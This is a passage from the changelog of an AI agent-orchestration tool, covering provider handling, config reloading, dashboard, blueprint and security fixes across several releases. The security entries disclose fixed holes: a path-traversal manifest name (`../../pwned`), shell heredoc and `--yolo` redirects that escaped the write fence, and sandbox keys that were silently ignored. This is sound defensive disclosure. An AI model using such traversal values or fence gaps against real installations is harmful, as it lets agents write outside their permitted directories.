  nothing, or bytes the store has lost, refuses the spawn by name. A
  compaction that replaces entries carrying stored parts with a text summary
  names the parts it dropped in the run log; the bytes stay in the store
  (#400).
- The bundled `reviewer` (0.2.5) takes screenshots: a `screenshots` region
  accepting `image/*`, filled with `--attach shot.png:screenshots` or a
  `@path` in `--criteria`, that the scan and deep-review stages read as the
  caller's evidence of intent or breakage (#400).
- A renamed-key table (`config/renamed.rs`) that every surface reads: the
  loader respells an old key in the file text before parsing, so a type
  error still points at its line; the unread-key warning does not report it;
  `lev doctor` warns with the same notice; and `lev update` lists it under a
  `renamed-keys` migration and rewrites the file. The next rename is one
  entry in that table. `Migration::apply` now receives the raw document too,
  so a migration can quote a key that serde no longer reads.

- The agent editor's *Inputs & outputs* tab reads as inputs and outputs:
  an *Input types* row (the stage's own, or what its regions take, with the
  regions listed under it), *Sent as text*, an *Output type* picked from
  the plain shapes and the mime registry rather than typed, and one
  *Output file* row per declared file. A fan-out's worker is picked from
  the agent's other stages or the installed agents instead of typed, with
  an *another…* row for an agent that is not installed here (#400).
- The agent editor's tools chooser offers MCP servers. Every `[[mcp_servers]]`
  in the config, and in the agent's own manifest, is a row that grants the
  server whole (`available_connectors`), and each server is asked for its
  tools when the Agents screen opens, so its tools appear one by one under
  their `server__tool` names as the answers land; a server that could not
  be asked says why on its row. A stage's tools row shows both (#400).

### Removed

- The opt-in Azure Artifact Signing step on the alpha build, along with the
  `id-token` grant that existed only for it. It was never configured, so every
  `lev.exe` to date shipped unsigned and nothing changes for users. The version
  resource in `lev.exe` stays. Should signing ever be wanted, the SignPath
  Foundation route in CONTRIBUTING is the one to add.

### Fixed

- An OpenRouter model that refuses the temperature parameter outright no longer
  fails the run. A reasoning or image model reached through OpenRouter can reject
  temperature with "Unsupported parameter: 'temperature' is not supported with
  this model" (the catalogue lists temperature for it anyway, since that
  describes the gateway, not the backend). Two gaps let this fail a run: the
  retry that drops temperature and resends only recognised "does not support" (a
  refused value), not this "is not supported"/"unsupported" wording (the
  parameter refused); and the retry lived only on the buffered path, so an image
  model reached by streaming never got it. Both are fixed - the wording is
  recognised, and buffered and streaming share one retry helper - so the request
  is resent without temperature and the model is remembered, and the rest of the
  run omits it up front (#400).
- A model that hands back the same file twice in one reply is stored once. Some
  image gateways (gemini-3-pro-image) return several byte-identical copies of a
  picture in a single call; the store is content-addressed, so the copies were
  already one file on disk, but each was kept as its own part and sent back to
  the next stage. Byte-identical produced parts are now de-duplicated, keeping
  the first. Parts that merely look alike but differ in any byte are untouched
  (#400).
- An image a stage drew reached the next stage, and an image-output model drew
  the subject it was asked for. Two faults in how typed media crossed a stage
  boundary made an image agent draw the wrong picture and then describe a
  different one:
  - `google/gemini-2.5-flash-image` ignores the system prompt and generates
    from its user turn, but a stage's prompt lands in the system blocks with a
    bare `Begin.` user nudge - the convention that makes a text model act - so
    the model drew the nudge: "draw a rabbit" came back as a generic "start of
    a journey" landscape. A model that does not read the system prompt now has
    it folded into the first user turn, so the model generates the asked
    subject. Whether a model reads the system prompt is the existing
    `supports_system_prompt` capability (settable per model in
    `[model_capabilities]`); no catalogue distinguishes the image model that
    ignores it from the one that honours it, so that one is a compiled one-off.
  - A model-produced image rode the assistant turn that made it, and a provider
    refuses or ignores an image inside an assistant turn (Anthropic answers
    `400: 'image' blocks are not permitted within assistant turns`), so the
    next stage never saw it and described the task text instead of the picture.
    A produced image is now lifted into a following user turn, where the next
    stage's model actually sees it.
- A run's `modified_files` missed a file a `shell` command created. Only a
  modifying tool that names a `path` (`write_file`, `edit_file`) was recorded,
  so an agent whose whole job was to draw a chart or build an artifact with a
  script left "what it changed" empty or naming only the scaffolding, while
  "browse the folder" found the file plainly. Now a batch that ran a `shell`
  call that landed scans the working directory for files modified since the run
  began (hidden entries skipped, bounded in breadth and depth) and folds them
  into the list. The scan adds to the list without touching
  `modified_file_count`, which counts modifying tool *calls* - a shell is not
  one - so a run that only shelled still reports its outputs on
  `GET /api/agents/{id}/files?source=modified` without double-counting a file a
  second shell call re-touched (#816).
- The agent editor's inspector wrapped its tab strip at its usual width,
  which cut the last tab in two and drew every row one line below where
  the mouse map had it, so a click landed on the row under the pointer.
  The strip shortens its titles when the full ones do not fit, labels are
  cut to their column, and the body is never wrapped. The inspector is
  wider, `Tab`/`Shift-Tab` walk a stage's tabs (the arrows change a row in
  place, as they do on every other panel, and `Esc` goes back to the
  graph), a live row's label is no longer drawn in the dim colour that
  meant "cannot be edited", a chooser keeps a long name clear of the
  note beside it, a button row is its label with nothing in front of it,
  and a stage's *Move up / down in the file* buttons are gone (the paths
  decide the flow, so the order in the file changed nothing) (#400).
- Starting a run from the dashboard that named a file with `@path` in the task
  attached that file twice: the screen resolved it against its working
  directory and the daemon resolved the same token again. A spawn now drops an
  exact repeat (same region, name and bytes), so the model sees the picture
  once. A file attached to two regions, or two different files, is unaffected
  (#400).
- `lev validate` warns (`blueprint-permission-clamped`) when a stage sets a
  granted tool more permissively than its built-in default, which a downloaded
  blueprint cannot do on its own: the runtime clamps `shell = "allow"` or
  `write_file = "allow"` back to its default, so the tool still asks. The line
  looked like a decision and silenced `implicit-shell-policy` without doing
  anything; the warning names how to make it stick, or to drop it (#400).
- A Rhai provider ships the mime types its models are built for, with a
  `// @mime_type <type> family=... [text=...] [extensions=...] [magic=...]`
  annotation, repeatable. The rows layer into every run's registry under the
  built-in table, so a run that resolves onto the provider knows the type,
  and the operator's config and a blueprint still win over it. `lev mime list`
  shows each with a `provider:<name>` source (#400).
- A model that cannot call tools (an image model such as Nano Banana, whose
  listing says `supports_tools = false`) was sent every tool call and result
  an earlier stage had left in the shared conversation, and its provider
  refused the request outright ("Function calling is not enabled for this
  model"), so a generate stage that a review stage looped back to died on
  its second visit. Such a model now gets that history as prose, what was
  called and what came back, and is advertised no tool whatever the stage
  granted (the run log says so), so an image model can sit inside an
  iterating graph (#400).
- The test suite's blueprint route tests wrote their `test-bp-*` blueprints
  into the developer's real `~/.leviath/agents`, and one that failed before
  its own clean-up left them there. They run in a temp dir of their own now,
  through the same kind of test-only path override the MCP routes use.
- The crates.io publish on a stable release stopped at `leviath-alloc`. An
  August hygiene commit marked the crate `publish = false` while the prod
  workflow's publish loop still named it and `leviath-cli`'s default allocator
  feature still pinned it by version, so the 0.5.8 release published
  `leviath-net` and then retried a refused publish for thirty minutes before
  giving up, leaving every other crate at 0.5.5 on the registry. The crate is
  publishable again (it had shipped there through 0.5.5 already), and
  `cargo xtask version --check` now reads each member's manifest and refuses
  a `publish = false` crate that the publish loop names or that another
  manifest pins by version.
- The publish loop's order was also wrong for the current dependency graph:
  `leviath-agent-client` sat before `leviath-tools`, which it tests against,
  and cargo resolves dev-dependencies when packaging, so the publish would
  have failed there next. The loop is reordered, and the same check now
  reads every member's dependencies and refuses a list that names a crate
  before one it depends on. The rest of 0.5.8 was published by hand from the
  tag in that order.
- `lev add` on a bundle file installs the blueprint under the name its
  `agent.leviath` declares. It used the file's stem, and `lev pack` names its
  output `<name>-<version>.leviath-bundle`, so installing a packed `coder`
  put `coder-1.2.0` on disk: `lev list` and the API showed `coder`, because
  they read the manifest, while `lev run coder`, `lev validate coder` and
  `lev remove coder` looked for a directory that was not there. The file's
  stem is now only the fallback for a bundle whose manifest declares no name,
  and a manifest name that is not a plain directory name is refused the same
  way a directory install refuses it. An install made before this fix keeps
  its old directory; `lev remove <name>-<version>` clears it.

## 0.5.9 - 2026-09-02

### Added

- `[providers] provider_order`, an ordered list of provider names, best
  first, that decides which configured provider serves a blueprint model
  named without one. It generalizes `default_provider` into a full ordering;
  left empty, resolution is exactly what it was. Naming a subscription
  transport (Codex, Claude Code) in the order is the deliberate opt-in that
  lets a plan win a bare model name at the priority it is listed. Every
  surface that writes config learned it: `GET /api/config` reports the
  order and `PUT` replaces it, `lev doctor` flags an entry naming no
  configured provider, and the config and OpenAPI schemas describe it.
- `lev providers`, which lists the configured providers with the current
  order, and `lev providers order <name>...` / `--clear` to set or drop it
  from the command line. An unknown name is refused with the known list
  rather than persisted as a silent no-op.
- The setup wizard's Defaults screen replaces the single "Default provider"
  chooser with a "Provider priority" list arranged in a drag-to-reorder
  modal (drag a row by its grip, or move it with Shift+arrows or K/J); the
  head of the order is written as `default_provider`.
- `install_tool`, a built-in that persists a Rhai tool to `~/.leviath/tools`
  so every future run can use it. Nothing an agent could do reached that
  directory before. It compiles the script first and refuses a reserved or
  malformed name, a `@tool` directive that disagrees with the name, an empty
  `@description`, an oversized source, an existing script without
  `overwrite`, a symlinked destination, or a `<name>.toml` sibling whose
  `[tool]` name differs. The written file leads with a provenance line
  naming who installed it and when. Like `write_file` and `shell` it
  defaults to `ask`.
- Tool groups in `available_tools`. An entry that starts with `@` grants a
  whole kind of tool rather than one: `@builtin` (every compiled-in tool),
  `@subagent`, `@scripts` (every Rhai tool, the agent's own and the global
  ones), `@mcp` (every tool every connected server advertises) and `@all`.
  Groups and names mix, so "every built-in plus these two scripts" is
  `["@builtin", "summarize", "cite"]` and "everything" is `["@all"]`. A group
  is resolved when the stage runs, so a script or MCP server added later is
  offered without editing the manifest, and it grants visibility only: every
  tool it reaches still goes through `tool_permissions`, the taint gate and
  the approval prompts. `submit_output` and `fan_out` are never granted by a
  group. `lev validate` refuses an entry that looks like a group and names
  none, checks `required_tools` against what the groups reach on this
  install (`required-tool-not-granted`), and reports an autonomous stage
  granting `@builtin` once for the group rather than once per blocking tool.
  The dashboard's tool chooser leads with the five groups and labels each
  tool by where it comes from, and `GET /api/tools` carries the same
  `groups` list for other clients.

### Changed

- `lev --help` groups the commands under Setup and configuration,
  Blueprints, Running agents, Inspecting runs, and Servers instead of one
  flat list of thirty. Every command is still `lev <command>`; only the help
  reads differently.

### Fixed

- The dashboard's task editor, response box, deny-with-feedback prompt and
  in-place document edit all submit on Ctrl+S. Ctrl+Enter reaches a program
  only under the kitty keyboard protocol; elsewhere it arrives as a plain
  Enter, and some macOS terminals swallow it or open a context menu on it,
  which left the keyboard no way to start a run. Ctrl+Enter still works
  where it arrives, and the hint bars name ^S.
- The provider-priority modal accepts K and J to move a row. Apple Terminal
  and others strip Shift from an arrow key before it reaches the
  application, so Shift+Up/Down was the only keyboard reorder and it was
  unreachable there.
- The `install_tool` summary and the Rhai tools page pointed at an
  `available_global_tools` stage key that does not exist. Both now say
  `@scripts`, which does what that key claimed to.

## 0.5.8 - 2026-09-01

### Changed

- A `tokens_per_minute` rate limit that throttles a run now says so. The first
  time a run waits on the token window the daemon logs a `warn` naming the
  limit, and `lev doctor` (with `GET /api/doctor`) flags a `tokens_per_minute`
  low enough to throttle almost every call. The limit was enforced for the
  first time in an earlier release after being parsed-but-inert, so a stale or
  placeholder value could silently serialize a run to about one call a minute,
  indistinguishable from a slow model. The fix each surface names is the same:
  raise it, or set `0` to disable the token window.

### Fixed

- A shell heredoc no longer hides a redirect from the write fence, and no
  longer has its own body mistaken for one. The fence reads a POSIX heredoc
  as the command it is: the body is stdin data, so a `>` inside it is text,
  while a real redirect beside the operator (`cat <<EOF > out`) keeps its
  target and stays held to the working directory. The regression it fixes:
  every `python3 - <<'EOF'` script of any substance held a `->` or a
  comparison and so was refused outright for "a redirect that cannot be
  read", even when it wrote nothing. Containment is unchanged - a heredoc
  whose body never ends or whose unquoted body would expand a `$(...)` is
  still refused, as is any heredoc on a shell that has none (`cmd.exe`),
  where the body lines would really run.
- The pre-flight refusal for a request that cannot fit the model's context
  window now names all three numbers it was computed from: the prompt count,
  the `max_output_tokens` reply budget, and the window. It used to print only
  the prompt against the window ("Token limit exceeded: 430 > 8192"), which
  read as false whenever the reply budget was what tipped the sum - the
  common case on a Rhai provider script left on its 8192-token
  `@max_context_tokens` default, where any stage asking for an 8192-token
  reply was refused with a message pointing at the wrong number. The docs now
  carry the script annotation table with its defaults and call the trap out.

## 0.5.7 - 2026-08-31

### Breaking

- A Rhai output validator that cannot run - it threw, ran past its operation
  budget, or returned something that is neither `()` nor a string - now
  rejects the submission by default, with the script's own error sent back to
  the model as retry feedback. It used to accept the answer unchecked, which
  shipped exactly the submissions the validator existed to catch: a validator
  whose first line is `parse_json(content)` throws on malformed output, and
  that throw waved the malformed answer through. Set
  `on_validator_error = "accept"` on the output block to restore the old
  acceptance, for blueprints that would rather end with an unchecked answer
  than risk ending with none - the tradeoff being that under the default a
  genuine script bug reads as "this answer is wrong" on every retry. The
  broken script is flagged on the run (`flags.broken_scripts`) in both modes.
  A declared JSON `schema` that fails to compile still skips its check and
  records the submission unchecked, deliberately (#756).
- `false` from a custom region's `on_write` hook is a surfaced rejection now,
  not a silent drop that reported success. A write from the model
  (`context_write`, `context_append`, a routed tool result) gets a real tool
  error carrying the refusal and its reason, and nothing is stored; a
  framework write (an assistant turn, a delivered message, a nudge) is stored
  unchanged with a warning, so a script can no longer silently delete the
  conversation record. A script that relied on `false` to filter framework
  writes should do that filtering in `render` or `on_overflow` instead. The
  hook also gained an upsert story: `ctx.entry` carries the write's `key`, an
  accept map may override it (`#{ content: "...", key: "..." }`), and `render`
  sees a last-wins view per key while shadowed entries stay in the store until
  eviction releases them (#754).

### Fixed

- Passing an `output_format` that differs from what the blueprint declares
  still retires its Rhai validator and JSON schema - a check written for one
  shape cannot judge another - but no longer does so silently: `lev run` warns
  on stderr, the REST spawn response carries an additive `warnings` array
  naming each retired check, and the daemon logs a line for every spawn path,
  sub-agent and ACP spawns included (#755).
- A script provider's reported usage goes through the same normalization the
  native parsers apply: `prompt_tokens` is read as the whole prompt with the
  cache counts inside it, so an OpenAI-shaped usage object forwarded verbatim
  is no longer double-counted, and a missing `total_tokens` is derived from
  the parts instead of being recorded as zero. Rows a script's `list_models`
  answers now also count as a real provider listing in `lev models list`
  (`"learned": true` under `--json`) instead of being mislabeled as rows from
  this build's table (#752).

### Added

- A `blueprint:` prefix on a seed path reads from the blueprint's own
  directory instead of the run's workdir
  (`seed = { files = ["blueprint:config/style.md"] }`, and the `glob` and
  `rhai` forms the same way), so an agent can ship the files it seeds from.
  The prefix is fenced inside that directory with no `[read_paths]` escape,
  because a blueprint does not ship files outside itself (#751).
- `lev validate` and `lev test` compile output validators and stage hook
  scripts beside the region scripts they already checked, so a script that
  would fail the spawn fails the command first. `lev validate` and
  `lev doctor` also name config keys nothing reads and `[model_providers.*]`
  script entries whose `.rhai` file is not on disk, along with the path that
  was looked for (#753).
- `GET /api/config` reports `default_model`, the model every stage runs on
  while it is set, and reports it as `null` rather than dropping the key when
  nothing is pinned. A console could read `default_provider` and not this, so
  its model picker drew an empty box over a machine that had a model pinned.
  The key is always sent, so its absence means the server predates the field
  rather than meaning nothing is set (#746).
- `PUT /api/config` can write `default_model` away: `"default_model": null`
  clears it and every stage goes back to the model its blueprint names, an
  absent key still leaves it alone, and a string still pins it. Setting it was
  a one-way door before, which matters because unset is usually the better
  state - a pinned model flattens a blueprint that chose a cheap model for its
  cheap stages onto one top-tier price. Same explicit-clear shape
  `remove_gateways` uses for gateways. `"default_model": ""` answers 400 and
  writes nothing: an empty string is not a model id, and a form that posts its
  empty box should hear about it rather than lose the setting (#746).

## 0.5.6 - 2026-08-30

### Breaking

- `lev add` refuses an agent whose manifest name is not a single safe path
  component, a manifest that is not valid TOML, and a directory containing a
  symlink. The name was read off the first `name` line and joined onto the
  agents directory unchecked, so `name = "../../pwned"` installed two levels up
  and removed whatever was there first (#664).
- Without `--allow-admin`, `lev serve` no longer mounts `POST
  /api/mcp/servers/{name}/login` and `/test` (they open a browser and spawn a
  server's command on the serving host), and `GET /api/doctor` runs only the
  offline checks and bills nothing. The billed doctor is `POST /api/doctor/live`,
  admin only and single-flight (409 while one runs). `lev doctor --offline`
  stops at the same point on the CLI (#667).
- A shell line whose redirect cannot be read ahead of time (a heredoc, a
  backtick, an unterminated quote, an unbalanced `$(`) is refused when it
  contains `>`, even when the target would have landed inside the workdir.
  Under `--yolo` such a line used to write anywhere (#668).
- Tool seeds and Rhai tool scripts answer to the same fences as the tool lane:
  workdir confinement, the write policy, and the run's write budget, which is
  now one budget shared from the first seed onward. A seed that would escape
  fails a required region and is skipped, with a warning, in an optional one.
  Seed files and Rhai seed results are capped at 900 KB like any script I/O
  (#669).
- A write refused by policy or declined at the prompt no longer spends the
  run's write budget (#666).
- Every save of `config.toml`, `mcp-auth.json`, an agent manifest, the
  dashboard's UI state and layouts, and the editor is atomic (staged beside the
  target, then renamed), so a crash mid-save cannot leave the file empty. The
  inode changes on each save: an open handle keeps the old bytes and a hard link
  stops following. Prompts handed to `$EDITOR` go to an owner-only, randomly
  named scratch directory instead of a predictable path in the shared temp dir
  (#671).
- For embedders of the library crates: `leviath-scripting` drops
  `SandboxConfig`, the `sandbox` module, `ScriptEngine::validate` and
  `Error::{RhaiError, CoreError}`; `parse_annotations`, `parse_tool_toml`,
  `SCRIPT_TOOL_MAX_OPERATIONS` and `HOOK_NAMES` are crate-private.
  `leviath-net::client_builder`, fourteen injected seams in `leviath-sys` and
  `leviath-agent-client::JsonRpcMessage::is_notification` are no longer public
  (#675).
- `[limits] exact_token_counting` is gone, and the guard it switched
  on is always on. Every inference lane (the stage's own call, the routing call,
  compaction, titling) now measures its request with the provider's tokenizer
  before sending it whenever the calibrated estimate plus the reply budget is
  at or above half the model's window, refuses one that would overflow, and
  feeds the count back into the estimate. A request under that line is sent
  unmeasured, so a short turn pays nothing. A config that still sets the key
  gets the unknown-key warning and loads with the rest of its `[limits]`. The
  count calls on Anthropic and Gemini now reuse a pooled connection and go
  through the provider's rate limiter; OpenAI's local tiktoken count moves off
  the async threads above 256 KB.
- For embedders of `leviath-providers`: `RateLimiter::with_defaults` is
  removed (build one with `RateLimiter::new(&RateLimitConfig { .. })`). The
  `openai_compat`, `text_tools` and `debug_http` modules, and
  `provider::{json_number, parse_tool_arguments, parse_openai_finish_reason,
  check_http_response, decode_json}` are crate-private;
  `tokenizer::approximate_count` is private (`count_tokens` still reaches it).
- For embedders of `leviath-runtime`: `pipeline` names what it re-exports
  instead of globbing every section. Still public from it: `AgentBlueprint`,
  `StageCursor`, `force_transition`, `is_terminal_status`,
  `WORKSPACE_CHECK_INTERVAL`, `ResolvedStage`, `SeededSpawn`,
  `spawn_agent_seeded`, `PersistWatermark`, `CompactionSettings`,
  `is_stage_specific`, `GateScriptRules`, `PolicyGate`, `ToolSensitivities`,
  `DynamicTools`, `ToolProgress`, `ToolService`, `noop_progress`,
  `StageLedger`, the `resolve` helpers (`ModelDefaults`, `ToolCatalog`,
  `ToolOwners`, `bare_default_model`, `expand_connector_grants`,
  `filter_tools_for_stage`, `model_key`, `providers_tried`,
  `resolve_stage_model`, `resolve_stages`), the stall, wedge and circuit
  settings, and the marker components. Everything else in `pipeline`, the
  `inference_usage`, `output_tool`, `runtime_info_tool` and `stage_seeds`
  modules, `gate_prompt`, `context_transform`, `convergence`,
  `transition_choice`, `ContextWindow::assemble`,
  `control_socket::handle_connection`, `ControlClient::with_token`,
  `FanOutWaiting::is_paused`, `TokenTotals::add_usage`, `ToolStage::detached`,
  `PipelineWorld::{spawn_from_blueprint, run}`, `WorldHost::{new,
  interactions, subscribe, set_redrive_interval}` and the other items nothing
  outside the crate used are crate-private (or compiled only for tests).
  Removed: the unused `taint::GatePrompt` trait, `AgentMessage::timestamp`
  and `StageSetup::output`, which nothing read.
- For anyone linking `leviath-cli` as a library: it now exposes only what the
  `lev` binary and its integration tests use. The `approvals`,
  `blueprint_edit`, `bundled`, `held_checkpoints`, `lint`, `read_path_report`,
  `render`, `shell_keys`, `tool_inventory`, `tools` and `tui` modules are
  crate-private; under `commands` only `agent_client`, `auth`, `ctl`, `daemon`,
  `daemon_service`, `dashboard`, `doctor`, `mcp`, `ps`, `run`, `serve`,
  `setup` and `update` stay public, under `daemon` only `client`, `lifecycle`,
  `mcp_pool`, `readiness` and `setup`, and inside those the items the binary
  does not reach (`serve::{ServerEvent, AppState}`, `serve::tls`,
  `dashboard::{AgentDisplayStatus, DashboardAgent}`, `timeline::analyze`,
  `ps::{offline_runs, format_offline, format_runs}`, `daemon::format_status`,
  `update::latest` and the rest) are crate-private. Removed:
  `AgentDisplayStatus::Idle` and the flow graph's `RunPhase::Idle`, which no
  run state ever produced; `DashboardAgent::{depth, taint_summary}` and
  `setup::import::Source::id`, which nothing read.

### Fixed

- A run's taint-gate audit (`stages/<n>/taint_audit.json`) keeps the decisions it
  recorded just before the run ended. The persistence lane keeps only the newest
  snapshot per run when several are queued together, and the sender marked the
  audit written when it built the job rather than when the job reached disk, so a
  coalesced-away snapshot took its gate events with it. Mid-run the next gate event
  rewrote the whole log and healed it; the last events before the run finished had
  no next event and were lost. What that cost in practice: a `--yolo` run waives
  the gate and records the override as `YoloAutoApprove`, and for an inline
  `submit_output` (the fast path, no tool lane between the block and the finish)
  that record never reached the file, so a run that published Private context to
  `GET /api/agents/{id}/result` left nothing behind saying so. The snapshot that
  records a run going terminal now always carries the whole log.
- The daemon rebuilds its provider registry when `config.toml` changes, so a provider you
  configure, replace or remove is picked up by the next run instead of at the next daemon
  restart. The registry was built once at boot: a user who ran out of credits on one provider,
  switched to another with `lev setup`, and started a new run watched it go to the old provider
  and fail, and neither restarting `lev serve` nor removing the key helped - only killing the
  daemon did. Every write path is covered, because they all write the same file: `lev setup`,
  `PUT /api/config`, and an editor. A run already under way keeps the provider its current stage
  started on, so nothing is swapped mid-stage, and a run parked because its provider had no
  credits left moves to the new one when you `lev resume` it. A provider whose credentials
  changed also has its circuit-breaker record cleared, so a replaced key is tried at once rather
  than serving out the old key's cooldown.
- `[security] allow_local_network`, `[limits] script_http_timeout_secs` and
  `[limits] script_http_max_per_host` follow `config.toml` instead of being
  whatever the daemon booted with. All three are copied into process-wide state
  because the shared HTTP client the script tools go through has no handle on
  the config, and the copy was written once at start-up. The per-agent
  `allow_local_network` check next to it already read the reloaded file, so the
  two halves disagreed in the direction that matters: turning the switch off
  refused the URL a script named, and went on following a redirect from a
  permitted URL down to loopback until the daemon was restarted.
- The taint gate re-reads `policy.toml` and the `rules/*.rhai` beside it when they change, so a
  rule you add is in force for the next run instead of at the next daemon restart. Both were read
  once at startup. The scripted half failed silently on top of that: the rule sources were read
  into the compiled checker, so editing a `.rhai` file changed nothing whatever and nothing said
  so. `lev policy add` printing the rule it just wrote while the gate went on blocking the call was
  the whole of the feedback. A `policy.toml` that will not parse keeps the policy already in force
  and warns once, rather than dropping an allowlist because a save landed half-written.
- `[observability]` reloads. Turning export on, pointing it at another collector, renaming the
  service, or turning it off reaches the next run instead of the next daemon restart. The sink and
  the OTLP log bridge were built once at startup, so the common case failed in the worst way
  available: you set `enabled = true`, start a run to watch it, and nothing arrives, which looks
  exactly like a collector that is not listening. The outgoing exporter is flushed before it is
  replaced, so what it had already recorded still reaches the old collector. The daemon's own log
  level is not part of this and still needs a restart: the process subscriber is installed from
  `--verbose` before any config is read.
- A global `[[mcp_servers]]` entry added, edited or removed under a running
  daemon reaches the next run. The servers were connected once at boot and the
  tools they advertise were cloned into the spawner, so `lev mcp add` and `POST
  /api/mcp/servers` wrote the file and stopped there: the server was in the
  config, `lev mcp list` showed it, and no run could call it until someone
  restarted the daemon, with nothing anywhere saying so. A run already under
  way keeps the servers it started with; a removed one stays connected for
  `[limits] mcp_idle_disconnect_secs` so nothing loses a tool mid-call, and an
  edited entry's old connection is replaced before the new one opens.
- `[security] allow_env_vars` and `credential_store` are read when an MCP
  server is connected rather than copied at boot, so a variable you have just
  allowed reaches an MCP `${VAR}` header. `daemon.md` said the allowlist took
  effect on the next load, which was true of script providers and not of MCP.
  A global server whose headers interpolate is reconnected when the list moves,
  which is what puts the new value in front of the next run.
- The `[limits]` the daemon's world is built with, and the whole `[title]`
  section, now follow `config.toml` while the daemon runs. That covers the
  inference pools (`max_concurrent_inferences` and its `_by_model` and
  `_by_provider` tables), the tool lane (`max_concurrent_tools`),
  `stream_inference`, the stall and wedge watchdogs, the provider circuit
  breaker, the inference retry schedule, `dead_cycles_before_relief`,
  `notify_spend_usd`, `max_agents_per_run`, `finished_retention_secs` and
  `interaction_timeout_secs`. Each was read once at boot and then fixed for the
  life of the process, so editing any of them and starting a run did nothing at
  all, with nothing to say so. Most of them reach the runs already going, since
  the engine reads them on every pass; the ones that only apply to what starts
  next are the ones nothing can change retroactively, such as a request already
  on the wire or a prompt already waiting. Lowering a concurrency limit takes
  back the slots nobody is holding and then narrows as the requests and tool
  batches in flight finish, so no work is cancelled to make room for the new
  number. Turning `[title]` on had been worse than doing nothing: spawn already
  read a fresh config, so the run was marked for a title, and the part that
  makes titles read the boot-time setting, saw titling switched off, and dropped
  the marker in silence. Both halves read the same file now.
- A run re-reads `[tool_permissions]`, `[safe_commands]`, `[security] read_paths` and the write
  ceilings when it resumes, so a run stopped on a tool it may not call, a path it may not read, or
  a ceiling it has hit can be freed by editing `config.toml` and running `lev resume`. Those were
  resolved once when the agent spawned, so the only way out was to cancel the run and start it
  again, losing everything it had done, and the file you were told to edit did nothing until you
  did. Resuming counts three ways: `lev resume`, answering an approval prompt (whoever answers may
  equally have changed the permission it was about), and the daemon paging a run back in from disk.
  A stage that is running keeps the snapshot it started on, and nothing the run has already spent
  or been granted is reset. The refusal a denied tool hands the model now says which setting lifts
  it and that resuming is enough.
- The daemon re-read, re-parsed and re-warned about a broken `config.toml` on
  every spawn and every `lev serve` request. The comment claimed the failing
  mtime was kept to avoid exactly that; the code only recorded it on a
  successful load. It is recorded either way now, so a broken file costs one
  `stat` per call and produces one log line per save. Loading again is logged
  too, which it never was.
- The daemon docs' list of settings that need `lev daemon restart` had gone stale in both
  directions: it named nine `[limits]` while ten more were boot-only and unmentioned, and it went on
  naming settings that had since been made to reload. One entry is left on it,
  `[limits] mcp_idle_disconnect_secs`, which is handed to the MCP pool when the pool is built and
  never re-read. Two tests keep the page and the field doc comments in step, so the next setting
  that changes side cannot leave the list behind.
- `lev models list` and `GET /api/models` answer from `config.toml` as it stands when you ask, so
  what they show is what your next run can use rather than what a running daemon can reach. The
  docs say so, because a provider appearing in the listing while a run could not reach it was
  reported as a bug in the listing (#684).
- The update check read the GitHub releases answer with no size cap, the one
  buffered remote read left after the daemon's caps landed. It now stops at
  the same 64 MiB as every other buffered body and reports the same
  `response body exceeded 64 MiB from api.github.com` message. The security
  page names it, and the one bounded-differently read (a chunked body on a
  script's `http_get`).
- The published schemas had fallen behind the parsers. `config.schema.json`
  refused `update_check`, four `[limits]` keys the daemon reads
  (`max_agents_per_run`, `notify_spend_usd`, `script_http_timeout_secs`,
  `script_http_max_per_host`) and the four per-model price overrides, so a
  config the CLI loads failed schema validation; `blueprint.schema.json` refused
  `describe_in_prompt` on a region, the key the context docs tell you to write;
  and `openapi.json` named no `401`, `405`, `408` or `503` anywhere, listed
  `200` on routes that answer `201`, `202` or `204`, and gave `GET /api/config`
  no shape. Each gap now has a test that reads the parser and holds the schema
  to it.
- `lev setup` no longer offers the Claude Code transport on its provider
  list, and with it the reasoning-effort row, the terms dialog on save, and
  the review-screen warning are gone. The transport itself stays: the
  `claude_code_enabled`, `claude_code_effort` and `claude_code_binary` keys,
  the `--claude-code` and `--claude-code-effort` flags, and the MCP import
  from Claude Code's own config all work as before, and a config that
  already has it on comes out of the wizard with it still on.
- A blueprint with a negative integer, or an unknown key under `[sandbox]`,
  no longer loads; the error names the key. `max_items = -1` used to read as
  the largest possible cap, and a few keys (a gate's `max_attempts`, a nudge
  `max`, `request_timeout_secs`, a `stuck_after_*` threshold) dropped the
  value without a word. A misspelled sandbox key such as `netwrok = false`
  was ignored, so the sandbox ran looser than the file said.
- Every read from a remote peer is capped. A provider's buffered JSON reply is
  cut at 64 MiB, one streamed frame (SSE or NDJSON) at 8 MiB, and one line
  from an MCP stdio server at 1 MiB; the same caps cover MCP HTTP replies and
  their event streams. Past a cap the inference or tool call fails with a
  message naming the cap and the peer instead of the daemon buffering until
  it is killed. The rest of an oversized MCP line is drained, so the next
  call to that server still works. The caps are constants in
  `leviath_net::read_caps`, not configuration.
- `gpt-realtime-*`, `gpt-*-transcribe`, `gpt-*-tts` and `gpt-image-*` no
  longer appear in the chat catalogue or route as chat models. They start
  with `gpt-` and speak other endpoints, and the name rule that routes a
  bare model id took them along.
- The script and tool routes' `?agent=<name>` is resolved through the same
  catalog `GET /api/blueprints` lists, so an agent under a configured
  `agent_paths` entry now shows its `tools/`, opens its hooks, and takes a
  `PUT` into its own directory rather than an empty one under
  `~/.leviath/agents`. `GET /api/runs?fields=waiting_on` was refused as an
  unknown field; every `RunMeta` field is allowed, and a test reads the
  struct so the next one cannot slip past (#643, #656).
- A blueprint's `[sandbox]` table reads `mounts` as well as `mount`. The
  schema and the `config.toml` docs both spell it `mounts`, and the parser
  read only `mount`, so a list copied from the config docs was silently
  ignored. Both with different lists is a load error naming the conflict, and
  a test now holds the schema to the parser's key lists table by table.
- `requests_per_minute = 0` under `[rate_limits.<provider>]` hung every call
  to that provider: the limiter waited for the request count to drop under
  zero, which it never could, and the wait sat in front of any HTTP timeout.
  A zero on either key now means no limit on that side, as
  `tokens_per_minute = 0` already did, and the config schema accepts it.
- `tokens_per_minute` never held a streamed call back. Every provider booked
  a call's tokens on the buffered path only, and the daemon streams by
  default, so the token window stayed empty and the limit did nothing in
  practice. A streamed call now books the total its usage frames name once
  the stream is done, for the built-in providers and script providers alike.
- `lev serve` cut `POST /api/mcp/servers/{name}/login`, `POST
  /api/mcp/servers/{name}/test` and `POST /api/doctor/live` at the 30 s
  request deadline. The login waits up to 300 s for the browser's consent
  page, so the handler was dropped, and the loopback listener and PKCE
  state with it, while the operator was still authorizing, and the caller
  got a 408. Those three routes now take an in-flight slot but no deadline;
  each is bounded by its own longer one, and the API guide's Limits section
  lists them.
- A streamed reply no longer loses text when the transport splits a
  character across two chunks. The stream reader checked every chunk for
